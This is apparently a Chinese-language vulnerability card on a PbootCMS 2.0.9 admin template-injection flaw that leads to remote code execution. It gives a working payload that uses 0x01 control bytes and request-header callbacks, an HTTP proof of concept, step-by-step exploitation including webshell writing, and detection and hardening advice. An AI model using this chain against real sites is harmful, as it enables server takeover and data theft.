---
id: web-php-rce-pbootcms-v209-siteinfo-iflabel-getallheaders-assert-callback
title: PbootCMS 2.0.9 后台站点信息 pboot:if 模板注入：函数名插 \x01 绕过检查，call_user_func/getallheaders 从请求头取 assert 回调与代码执行
type: scenario
domain: web
path: web/php/rce
technique: pbootcms-v209-siteinfo-iflabel-getallheaders-assert-callback
tags:
- php
- pbootcms
- cms
- template-injection
- stored-injection
- rce
- control-character
- getallheaders
- call-user-func
- assert
- header-based-input
- backend
cve: []
severity: high
confidence: high
affected_versions: PbootCMS 2.0.9（2020-05-05 版本，2020-06-18 更新；原文测试版本，未给出修复版本与影响区间）
status: verified
created: '2026-11-22'
updated: '2026-11-22'
verification:
  verified_by: verifier-V1006
  verified_at: '2026-11-22T03:39:22+08:00'
  notes: 已对照原文全文与全部7张图片（含03/04/06放大裁切）核对：2.0.9后台站点信息尾部信息写入 pboot:if(call_user_func<0x01>(next<0x01>(getallheaders<0x01>()),next<0x01>(array_reverse<0x01>(getallheaders<0x01>()))) 标签、Cookie设assert、Proxy-Connection设待执行代码、响应回显whoami、parserIfLabel两道检查与黑名单正则均与原文/截图一致；卡内payload为原文截图的等价整理（原文截图尾部多一个右花括号），无sources/URL/文章ID。未验证点：getallheaders返回顺序原文未展开，next/array_reverse命中的具体请求头为推断；原文未明确2020-06-18更新后是否仍受影响；未复跑PoC。
url: /docs/web/php/rce/web-php-rce-pbootcms-v209-siteinfo-iflabel-getallheaders-assert-callback/
draft: false
kb_aliases:
- PbootCMS 2.0.9 任意代码执行
- pboot:if 请求头传参
- getallheaders 无参数 RCE 思路
- call_user_func assert 回调
- 站点信息 尾部信息 模板注入
- 控制字符绕过 function_exists
---

## 一句话结论

PbootCMS 2.0.9 后台“基础内容 → 站点信息”的尾部信息等字段会被前台模板当作内容解析，插入 `{pboot:if(表达式)}...{/pboot:if}` 后，`ParserController::parserIfLabel()` 会把表达式拼进 `eval('if(...)')` 执行。函数名与括号之间插入 `\x01` 控制字符即可让函数名校验正则 `([\w]+)([\/\*\<\>\%\w\s\\\\]+)?\(` 提取不到函数名而放行（PHP 引擎仍能正常调用）；再把回调名与待执行代码放进请求头，用 `call_user_func(next(getallheaders()), next(array_reverse(getallheaders())))` 在渲染时取出，使模板内容与请求中都不出现 `system` 等黑名单关键字，最终 `assert("system('whoami')")` 执行任意 PHP 代码。

## 原理

- **存储注入入口**：PbootCMS 后台“基础内容 → 站点信息”中的统计代码、尾部信息等字段是允许 HTML/模板片段的配置，保存后参与前台页面渲染（尾部信息输出在页面底部）。管理员在这里写入的 `{pboot:if(...)}` 不会被转义，而是作为模板标签交给模板解析器。
- **求值 sink**：`apps/home/controller/ParserController.php` 的 `parserIfLabel()` 用正则提取 `{pboot:if(表达式)}...{/pboot:if}` 中的表达式，再以 `eval('if(' . $expr . '){$flag="if";}else{$flag="else";}')` 求值——表达式本身是真实 PHP 代码，`eval` 是语言结构，不受 `disable_functions` 限制。
- **第一道检查（函数名）**：`preg_match_all('/([\w]+)([\/\*\<\>\%\w\s\\\\]+)?\(/i', $expr, $matches2)` 提取每个括号前的函数名，若 `function_exists($value) && !in_array($value, $white_fun)`（白名单仅少量内置函数）则标记危险并跳过该标签。
- **绕过一：控制字符隔断函数名**：在函数名与 `(` 之间插入 `\x01`（`call_user_func<0x01>(`），`\x01` 既不属于 `[\w]` 也不属于可选字符类 `[\/\*\<\>\%\w\s\\\\]`，正则无法把“函数名+可选字符+括号”连起来匹配，函数名提取失败；而 PHP 引擎允许函数名与括号之间存在 `\x00-\x20` 控制字符，照常完成调用。该 trick 来自 KCon 2019《PHP 动态特性的捕捉与逃逸》：基于 PHP-Parser 的静态分析无法处理控制字符，PHP 引擎却可执行（`printf<char>('hello world')`）。
- **绕过二：黑名单之外的动态调用 + 请求头传参**：第二道检查是字面量黑名单正则，拦截 `$_GET[`/`$_POST[`/`$_REQUEST[`/`$_COOKIE[`/`$_SESSION[`、`file_put_contents`、`file_get_contents`、`fwrite`、`phpinfo`、`base64`、反引号、`shell_exec`、`eval`、`assert`、`system`、`exec`、`passthru`、`print_r`、`urldecode`、`chr`、`include`、`request`、`__FILE__`、`__DIR__`、`copy` 等。`call_user_func`、`getallheaders`、`array_reverse`、`next` 都不在黑名单里；把可控输入转移到请求头（PHP 无参数 RCE 的常见考点），模板与数据库里就不出现任何被拦关键字。
- **组合链**：存入的标签为
  `{pboot:if(call_user_func<0x01>(next<0x01>(getallheaders<0x01>()),next<0x01>(array_reverse<0x01>(getallheaders<0x01>())))}test{/pboot:if}`。
  访问前台首页时，`getallheaders()` 返回当前请求的全部请求头数组；`next()` 取数组第 2 个元素的值、`next(array_reverse(...))` 取倒数第 2 个元素的值（具体命中哪个头取决于请求头顺序，原文通过排列请求头让它们分别落在两个指定头）。原文把 `Cookie` 设为 `assert`（回调名）、`Proxy-Connection` 设为 `system('whoami')`（待执行代码），于是运行时等价于 `call_user_func("assert", "system('whoami')")`；PHP 5 的 `assert()` 会把字符串参数当作 PHP 代码执行，最终回显 `whoami` 结果。
- **为什么成立**：校验发生在“存储时的字符串”上，攻击者用控制字符让校验器“看不清”函数名；真正求值的是 PHP 引擎，它对同一字符串的解释与校验器不一致（类似解析差异/二次解释），再叠加黑名单覆盖不全与请求头直取输入，形成“后台配置写入 → 前台渲染 → RCE”的完整链。前置条件是能进入后台编辑站点信息（弱口令/默认口令/其他后台入口），因此是后台到前台的 RCE。

## 触发条件

- 目标为存在 `pboot:if` 表达式 `eval` 解析且黑名单未覆盖 `call_user_func`/`getallheaders`/`array_reverse`/`next` 的 PbootCMS 版本（原文实测 2.0.9，2020-05-05 版本；2020-06-18 更新后仍按原文可绕过所示检查）。
- 攻击者已获得后台管理员权限，能编辑“站点信息 → 尾部信息/统计代码”等会被前台解析的字段。
- PHP 版本支持字符串回调语义（如 PHP 5 的 `assert('code')` 会把字符串当代码执行；PHP 7+ 需 `zend.assertions=1` 且 assert 不再 eval 字符串，链需改用其他回调）。
- 目标未禁用 `call_user_func`、`getallheaders` 等所用函数，且前台页面确实渲染该配置字段。

## 利用步骤

1. 登录后台（弱口令/默认口令/其他入口获得管理员），进入“基础内容 → 站点信息”。
2. 在“尾部信息”等字段填入（`<0x01>` 为真实 0x01 控制字节，需用 Burp Hex 或原始字节写入）：
   `{pboot:if(call_user_func<0x01>(next<0x01>(getallheaders<0x01>()),next<0x01>(array_reverse<0x01>(getallheaders<0x01>())))}test{/pboot:if}`
   保存。
3. 访问前台首页并抓包，在请求头中设置 `Cookie: assert`（回调名，assert 会把第二个参数当 PHP 代码执行）与 `Proxy-Connection: system('whoami')`（想执行的 PHP 代码）；按 payload 的取值位置调整请求头顺序，使 `next(getallheaders())` 命中 `assert`、`next(array_reverse(getallheaders()))` 命中待执行代码。
4. 观察响应中出现 whoami 输出（原文为 `域名\用户` 形式），确认代码执行。
5. 将 `Proxy-Connection` 换成其他 PHP 代码（如读文件、写 webshell），注意仍要避开黑名单字面量，必要时用字符串拼接/变量函数拆分函数名。

## PoC

```text
# 后台“站点信息 → 尾部信息”保存（<0x01> 为 0x01 控制字节）：
{pboot:if(call_user_func<0x01>(next<0x01>(getallheaders<0x01>()),next<0x01>(array_reverse<0x01>(getallheaders<0x01>())))}test{/pboot:if}

# 前台请求（请求头顺序按 payload 取值位置调整；原文抓包中 Cookie 提供回调名、Proxy-Connection 提供代码）：
GET / HTTP/1.1
Host: target
Proxy-Connection: system('whoami')
Cookie: assert

# 渲染时等价于 call_user_func("assert", "system('whoami')")，响应中回显 whoami 结果。
```

说明：原文在 PbootCMS 2.0.9 本地环境实测，图中响应回显了 whoami 输出；未在真实目标复跑。

## 变体与关联

- **同 sink 不同入口/绕过**：[[web-php-rce-pbootcms-v301-backend-siteinfo-iflabel-backslash-arrayfilter-session-callback]]（同为后台站点信息，但用 `pboot\:if` 反斜杠 + `stripcslashes` 绕过标签替换、`array_filter`/`session_id` 取回调，环境 V3.0.1）；[[web-php-rce-pbootcms-message-iflabel-doublewrite-eval-checks-bypass]]（2.0.7/2.0.8 留言板存储注入，双写绕过 str_replace，`fputs(fopen())` 写 webshell）；[[web-php-rce-pbootcms-keyword-iflabel-memberlabel-doublewrite-bypass]]（V3.0.4 前台 keyword 注入）；[[web-php-rce-pbootcms-iflabel-dynamic-function-waf-rasp-bypass]]（V3.1.2 前台参数注入，三元拼接函数名绕过 WAF/RASP）。
- **变体**：回调名可用 `assert`（PHP 5 字符串求值）、`create_function` 之外的其他动态回调；也可把 `system` 用三元/字符串拼接成运行时字符串再调用（见 3.1.2 卡）；请求头来源可换 `User-Agent` 等任意头，只要能控制取值位置。
- **同类思路**：其他自研模板引擎/CMS 若把标签表达式 `eval` 求值且校验基于同一字符串的字面匹配，可用控制字符制造“校验器与执行器解释不一致”，并把函数名/参数移到请求头、Cookie、session 等非黑名单通道。
- **边界**：PHP 7+ 的 `assert` 默认不执行字符串（需 `zend.assertions=1` 的旧行为），2.0.9 卡的黑名单在后续版本已加入 `getallheaders`/`array_reverse` 等关键字（V3.0.1 起），目标版本升级后本链失效；后台口令强且无其他后台入口时无法写入；`call_user_func`/`getallheaders` 被禁用时需换函数。

## 检测与防御

- **请求侧**：参数/请求头中出现 `pboot:if`、`{/pboot:if}`、`call_user_func`、`getallheaders`、`array_reverse`、`assert`，Cookie 值为函数名（如 `assert`）、自定义头值为 PHP 代码片段等异常组合；同一源短时间内多次提交含模板标签的后台配置请求。
- **内容侧**：后台配置字段（站点信息、统计代码、尾部信息、描述等）出现 `{pboot:` 模板标签、0x00-0x20 控制字符、函数名与括号间夹控制字符的形态（如 `call_user_func\x01(`）；对配置变更做审计与告警。
- **代码审计**：全局搜索 `eval(` 与 `parserIfLabel` 式“从模板标签提取表达式再 eval”的实现；确认黑名单是否基于字面量匹配、是否对控制字符/编码做归一化；确认管理员可控字段是否进入模板解析。
- **修复/加固**：模板表达式改为受限 AST 白名单求值，禁止在标签中执行任意 PHP；对输入先做控制字符归一化再校验；后台强口令 + MFA/IP 白名单，最小化可编辑模板配置的管理员；`disable_functions` 覆盖 `assert`/`call_user_func`/`getallheaders` 等，`open_basedir` 限制站点目录；升级到已修复版本。
